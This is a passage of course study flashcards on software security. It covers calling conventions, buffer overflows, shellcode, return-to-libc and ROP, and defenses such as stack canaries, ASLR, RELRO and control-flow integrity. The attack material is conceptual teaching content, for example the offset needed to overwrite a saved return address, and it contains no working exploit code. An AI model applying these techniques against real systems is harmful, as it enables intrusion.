**A28:** `push rbp; mov rbp, rsp; sub rsp, 8; mov rcx, rdi; add rcx, rsi; mov [rbp-8], rcx; mov rax, [rbp-8]; mov rsp, rbp; pop rbp; ret`

**Q29:** What is frame pointer omission, and how does it change the prologue and epilogue?
**A29:** Stack addresses are relative to rsp instead of rbp, so rbp becomes a general-purpose register. `mov rbp, rsp` and `pop rbp` are omitted. gcc: `-fomit-frame-pointer`, enabled in O1-O3.

### Other calling conventions

**Q30:** How do 32-bit conventions differ from 64-bit conventions in general?
**A30:** They pass more, sometimes all, parameters via the stack. In some of them the callee cleans up the stack parameters (`ret n`).

**Q31:** cdecl vs. stdcall?
**A31:** Both 32-bit with all parameters on the stack. cdecl: the caller cleans up the stack. stdcall: the callee cleans up.

**Q32:** Which registers do fastcall and thiscall use for parameters?
**A32:** fastcall: ecx, edx. thiscall: ecx. Both are 32-bit, and the callee cleans up the stack.

**Q33:** Microsoft x64 vs. System V AMD64?
**A33:** Microsoft: 4 parameters in registers (rcx, rdx, r8, r9). System V: 6 (rdi, rsi, rdx, rcx, r8, r9). In both, the caller cleans up the stack.

### Arrays, strings & dangerous functions

**Q34:** What are the properties of arrays in C?
**A34:** Consecutive elements of the same type without gaps in memory, one- or multidimensional, fixed size. Dynamic arrays can be resized if full. A separate length variable often stores the fill level.

**Q35:** At which address is arr[i], and how much memory does `uint16_t arr[13]` need?
**A35:** Base address + i · element size. 13 · 2 bytes = 26 bytes.

**Q36:** What is a C string, and how is its length determined?
**A36:** A mutable, zero-terminated array of ASCII characters. strlen() counts the characters until the first NULL byte.

**Q37:** An 8-byte array contains `T e s t \n \0 a b`. What does strlen() return?
**A37:** 5: T, e, s, t and \n. The terminator is not counted, and "ab" does not belong to the string.

**Q38:** Why are arrays security-critical in C?
**A38:** After compilation to assembly, arrays do not encode their size, and C/C++ compilers do not enforce strict bounds checks.

**Q39:** Why are `strcpy`, `memcpy` and `gets` dangerous?
**A39:** They do not respect array boundaries. strcpy copies src even if dst is smaller, memcpy copies n bytes even if dst is smaller than n, and gets stores the input even if it does not fit into the buffer.

**Q40:** What is a buffer overflow?
**A40:** An out-of-bounds write past the end of a buffer. Adjacent memory is overwritten with attacker-controlled data.

**Q41:** `char buf[16]` lies directly below the saved rbp. How many bytes must be written before the saved rip is overwritten?
**A41:** `[+]` 16 (buffer) + 8 (saved rbp) = 24 bytes. Bytes 25-32 overwrite the saved rip, provided there is no padding or other variable in between.

---

# 09 Software Security #3: Code Injection and Code Reuse

### Code injection

**Q1:** What is shellcode?
**A1:** Attacker-controlled code that is executed after a memory corruption attack. It is the payload of an exploit and was never intended by the developer (weird machine).

**Q2:** Which two assumptions must hold for a shellcode attack?
**A2:** The attacker can inject the shellcode into the memory of the running process, and this memory is executable.

**Q3:** Which goals can an attacker pursue with shellcode?
**A3:** For example: start a shell, offer remote access, read or write files, change security settings, or cause a denial of service.

**Q4:** Why are stack addresses predictable without defenses?
**A4:** The stack layout of a program is quite deterministic and the stack base address is static. Repeated runs therefore result in equal addresses.

**Q5:** What is a NOP sled?
**A5:** A sequence of nop instructions ("do nothing") in front of the shellcode. Execution may start anywhere in it, so the exact address does not have to be known.

**Q6:** What prevents classical shellcode attacks?
**A6:** A non-executable stack (NX bit, W^X; DEP in Windows): injected data can no longer be executed as code.

**Q7:** When is injected code a threat despite the NX bit?
**A7:** If the memory permissions are (or can be) set to executable, e.g., because the program was built with an executable stack.

### Code reuse

**Q8:** Why does a non-executable stack not stop code reuse attacks?
**A8:** The attacker does not execute injected data, but existing code of the program or its libraries, which is executable anyway.

**Q9:** What is return-to-libc?
**A9:** A simple form of code reuse: the control flow is diverted to an entire existing function, e.g., in libc.

**Q10:** Why is return-to-libc harder on x64 than on 32-bit x86?
**A10:** On 32-bit x86, function parameters are on the stack. On x64, the first parameters are passed in registers, which an overflow of the stack does not control directly.

**Q11:** What is Return-Oriented Programming (ROP)?
**A11:** A code reuse technique that reuses parts of existing functions instead of entire functions.

**Q12:** What is a ROP gadget?
**A12:** A short piece of existing code that ends in a `ret` instruction.

**Q13:** What is a ROP chain?
**A13:** Several gadgets executed one after another: the ret of each gadget leads to the next one.

**Q14:** Aligned vs. unaligned gadget?
**A14:** Aligned: starts at an instruction boundary intended by the compiler. Unaligned: starts in the middle of an instruction. This is possible because x86 instructions have variable lengths.

**Q15:** Where does rsp point just before a function executes ret?
**A15:** To the saved rip, i.e., the return address.

### Comparison

**Q16:** Code injection vs. code reuse?
**A16:** Injection adds new code and requires executable memory. Reuse leverages existing code and also works with the NX bit set. In practice, both are equally powerful.

**Q17:** Which defenses make code reuse attacks harder?
**A17:** ASLR (code addresses are unknown), stack canaries and shadow stacks (protect the return address), and CFI (only valid targets are allowed).

---

# 10 Software Security #4: Exploitation Defenses

### Overview

**Q1:** What is the general idea behind exploitation defenses?
**A1:** Exploitation techniques rely on assumptions. Defenses challenge these assumptions and thereby impede exploitation.

**Q2:** Which defensive idea addresses which attacker assumption?
**A2:** Code on the stack can be executed: mark the stack as non-executable. The saved rip can be manipulated: guard the saved rip. The memory layout is known: hide the memory layout. Any location can be a call target: restrict call targets.

**Q3:** How does a non-executable stack work?
**A3:** The MMU enforces that a page is either writable or executable, never both (W^X). The NX bit in the page table entry marks pages as non-executable. Windows calls this Data Execution Prevention (DEP).

**Q4:** Why can the stack be marked as non-executable without breaking normal programs?
**A4:** There is no obvious reason why the stack should ever contain code.

### Stack canaries

**Q5:** What is a stack canary (stack cookie)?
**A5:** A random, secret 8-byte value placed between the local variables and the saved rbp/rip. It acts as a guard for the saved pointers.

**Q6:** How does a canary detect a buffer overflow?
**A6:** A contiguous overflow must overwrite the canary before it reaches the saved rbp/rip. The program checks the canary before returning and aborts if it was changed.

**Q7:** How does gcc implement stack canaries?
**A7:** With `-fstack-protector`. The prologue copies the canary from thread-local storage (`fs:0x28`) into the stack frame. Before returning, both values are compared; on a mismatch `__stack_chk_fail` is called.

**Q8:** When is the canary generated, and does it change?
**A8:** Upon thread creation (one canary per thread). It does not change during runtime.

**Q9:** Why does gcc place a zero byte into the canary?
**A9:** String functions terminate upon zero bytes, so this stops string-based overflows.

**Q10:** Against what do canaries protect, and what are their limits?
**A10:** They protect against contiguous overwrites such as buffer overflows. They do not protect against writes to a freely chosen address, or if the canary value leaks and zero bytes can be written.

### ASLR

**Q11:** What is Address Space Layout Randomization (ASLR)?
**A11:** A defense that randomizes the locations of code, stack, heap and libraries in user space, so that addresses are no longer predictable.

**Q12:** What is the basic idea of ASLR in Linux?
**A12:** Randomize the base addresses of the libraries (and of the main program) and use call trampolines instead of direct calls.

**Q13:** What is Position Independent Code (PIC), and why does ASLR require it?
**A13:** Code that executes correctly regardless of the address where it is stored. ASLR needs it because the addresses of modules may change. Calls are therefore encoded relative to the instruction pointer.

**Q14:** What are `-fPIC` and `-fPIE` for?
**A14:** `-fPIC`: position-independent code for shared libraries. `-fPIE`: position-independent executables (PIE), so that the main program can be randomized, too.

**Q15:** How much entropy does ASLR provide according to the lecture, and what can reduce it?
**A15:** From 22 bits (stack) to 28 bits (libc). Huge-page alignment (2 MiB) can reduce the entropy.

**Q16:** Why is a leaked address a problem for ASLR?
**A16:** Only base addresses are randomized; there is no randomization within a library. One known address therefore reveals the layout of the entire library.

### GOT, PLT & RELRO

**Q17:** What is the Global Offset Table (GOT)?
**A17:** A table that stores the addresses of external functions and of external/global variables.

**Q18:** What is the Procedure Linkage Table (PLT)?
**A18:** A table of code stubs for calling dynamically located functions. Each stub jumps to the address stored in the corresponding GOT entry.

**Q19:** How does a call to an external function work with PLT and GOT?
**A19:** The program calls the function's PLT stub. The stub jumps to the address in the GOT entry, i.e., to the function at its randomized address.

**Q20:** Why can code find the GOT and PLT despite ASLR?
**A20:** They are at a fixed location relative to the code within the current module.

**Q21:** What is lazy binding?
**A21:** Addresses of external functions are resolved only upon their first use. The first call invokes the address resolution function via PLT[0]; subsequent calls use the address stored in the GOT.

**Q22:** What is eager binding?
**A22:** The loader fills the entire GOT with the absolute addresses at load time.

**Q23:** What is Full RELRO, and which problem does it solve?
**A23:** Relocations Read-Only: after eager binding, the loader marks the GOT as read-only. This prevents manipulation of the function pointers in the GOT.

**Q24:** Compare lazy binding and Full RELRO.
**A24:** Lazy binding: faster program load, but the GOT must stay writable (less secure). Full RELRO: longer load time, but a large security gain.

### Control Flow Integrity (CFI)

**Q25:** What is the goal of Control Flow Integrity?
**A25:** To restrict returns, indirect calls and indirect jumps to valid targets, because code pointers in memory could have been modified.

**Q26:** Forward CFI vs. backward CFI?
**A26:** Forward CFI protects indirect calls and jumps. Backward CFI restricts valid return targets: ret must go back to the instruction right after the call site.

**Q27:** What is a shadow stack?
**A27:** A backward CFI mechanism that saves the return address twice: in the normal stack frame and in a separate memory region. Both are compared before returning; if they differ, the return is aborted.

**Q28:** How is Intel's CET shadow stack protected against modification?
**A28:** It is a dedicated memory region that is mapped, but that the process cannot read or write. A special page table marking (non-writable and dirty) lets the hardware identify it.

**Q29:** Where is the Intel CET shadow stack supported according to the lecture?
**A29:** In the user space of Linux (since kernel 6.6 / glibc 2.39) and Windows (10+). Not by macOS, and not for kernel code of Linux/Windows.

**Q30:** Direct vs. indirect call?
**A30:** Direct: the address is hard-coded, e.g., `call fun_b`. Indirect: the address is computed at runtime, e.g., `call rcx`.

**Q31:** Why are indirect calls often inevitable?
**A31:** Some call targets can only be determined at runtime, e.g., for dynamically linked libraries, polymorphic code (C++ classes) or function pointers.

**Q32:** Why does forward CFI restrict indirect calls to function starts?
**A32:** Benign function executions always start at the function start; there is no benign need to call into the middle of a function. Function starts are known at compile time, their addresses at link time.

**Q33:** How does Intel CET's Indirect Branch Tracking (IBT) work?
**A33:** The compiler places an `endbr` marker at function starts. The CPU checks whether an indirect call or jump targets an endbr instruction.

**Q34:** How does Microsoft's Control Flow Guard (CFG) work?
**A34:** In software: indirect jumps are redirected to a check function, which looks up the target in a bitmap. The bitmap has 2 bits per 16-byte address range.

**Q35:** What do the 2-bit entries in the CFG bitmap mean?
**A35:** {0,0}: jump disallowed. {0,1} or {1,0}: jump allowed only to the start of the 16-byte range. {1,1}: jump allowed to the whole range.

**Q36:** Why does CFG work well with 16-byte-aligned functions?
**A36:** If the compiler aligns functions to 16 bytes, the start of the range is the function start. An allowed jump can then only go to the beginning of a function.

### Summary

**Q37:** Summarize the five defenses of the lecture in one sentence each.
**A37:** Non-executable stack: injected data is not executed. Canaries: shield stack metadata from overflows in local variables. ASLR: randomizes base addresses. CFI: restricts return, call and jump targets. Memory-safe languages: an alternative that avoids the problem.

**Q38:** Why are several defenses combined?
**A38:** `[+]` Each defense challenges only one assumption and has its own limits. Together they raise the bar for exploitation.
